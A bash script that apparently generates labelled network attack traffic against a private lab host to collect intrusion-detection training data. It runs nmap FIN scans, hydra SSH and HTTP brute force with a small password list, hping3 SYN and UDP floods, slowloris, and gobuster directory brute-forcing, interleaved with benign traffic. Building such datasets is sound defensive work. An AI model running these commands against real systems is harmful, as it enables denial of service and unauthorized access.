#!/bin/bash
# run_round_v4b.sh — v4 collection round, SETTING B (unseen-test settings).
# Same structure/log format as run_round_v4.sh but every attack uses DIFFERENT settings,
# so this round can serve as the unseen test for the new classes:
#   scan      : FIN scan (-sF) over 1-300        (was --top-ports 100 SYN scan)
#   bruteforce: hydra -t 8                         (was -t 4)
#   synflood  : -S -p 443 (CLOSED port) -i u30000  (was -p 80 -i u50000)  <- the hard closed-port case
#   udpflood  : --udp -p 161 -i u30000             (was -p 53 -i u50000)
#   slowloris : -c 150 -i 5 -r 30                   (was -c 200 -i 10 -r 50)
#   webattack : gobuster + extensions php,html,txt  (was plain gobuster)
#
# usage:  ./run_round_v4b.sh 12
set -u
R=${1:?usage: ./run_round_v4b.sh <round_number>}
T=10.10.10.2
LOG=~/round${R}_attack_log.csv
echo "label,start_ms,end_ms" > "$LOG"

ms(){ date +%s%3N; }
have(){ command -v "$1" >/dev/null 2>&1; }

[ -f "$HOME/pw.txt" ]  || printf 'password\n123456\nadmin\nletmein\nSummer2024\n' > "$HOME/pw.txt"
[ -f "$HOME/web.txt" ] || printf 'admin\nlogin\nindex.html\nconfig\nbackup\nuploads\nphpmyadmin\n.git\nrobots.txt\nserver-status\n' > "$HOME/web.txt"

attack(){
  label=$1; shift
  sudo -v
  echo "[$(date +%T)] START $label"
  s=$(ms); "$@" >/dev/null 2>&1; e=$(ms)
  echo "$label,$s,$e" >> "$LOG"
  echo "[$(date +%T)] END   $label  ($(( (e - s) / 1000 ))s)"
}

normal(){
  end=$(( $(date +%s) + $1 ))
  while [ $(date +%s) -lt $end ]; do
    case $((RANDOM % 5)) in
      0) curl -s  -o /dev/null http://$T/ ;;
      1) curl -s  -o /dev/null http://$T/page$RANDOM.html ;;
      2) curl -sk -o /dev/null https://$T/ 2>/dev/null ;;
      3) have dig && dig +time=2 +tries=1 @$T host$RANDOM.lan >/dev/null 2>&1 ;;
      4) sshpass -p 'Summer2024' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 victim@$T 'uptime' >/dev/null 2>&1 ;;
    esac
    sleep $(( RANDOM % 3 + 1 ))
  done
}

echo "=== ROUND $R (v4b / setting B, unseen) : attacker $(hostname) -> $T ==="
echo "[$(date +%T)] normal traffic (3 min)"; normal 180

# ---- A. unbloated TCP attacks, DIFFERENT settings ----
sleep 15; attack scan       nmap -sF -p 1-300 $T                        # FIN scan (no SYN flag)
sleep 15; attack bruteforce hydra -l victim -P "$HOME/pw.txt" -t 8 -f ssh://$T
sleep 15; attack synflood   sudo timeout 5 hping3 -S -p 443 -i u30000 $T  # CLOSED port 443

# ---- B. new protocols / layers, DIFFERENT settings ----
sleep 15
if have hping3; then
  attack udpflood sudo timeout 5 hping3 --udp -p 161 -i u30000 $T
else echo "[skip] udpflood: hping3 missing"; fi

sleep 15
if have slowhttptest; then
  attack slowloris slowhttptest -c 150 -H -i 5 -r 30 -u http://$T/ -l 60
elif have slowloris; then
  attack slowloris slowloris -s 150 $T
else echo "[skip] slowloris: slowhttptest/slowloris missing"; fi

sleep 15
if have gobuster; then
  attack webattack gobuster dir -q -u http://$T/ -w "$HOME/web.txt" -x php,html,txt -t 20
elif have hydra; then
  attack webattack hydra -l admin -P "$HOME/pw.txt" -f $T http-get /admin/
else echo "[skip] webattack: gobuster/hydra missing"; fi

sleep 15; echo "[$(date +%T)] normal traffic (2 min)"; normal 120

echo "[$(date +%T)] ROUND $R FINISHED  -> $LOG"
echo "--- $LOG ---"; cat "$LOG"
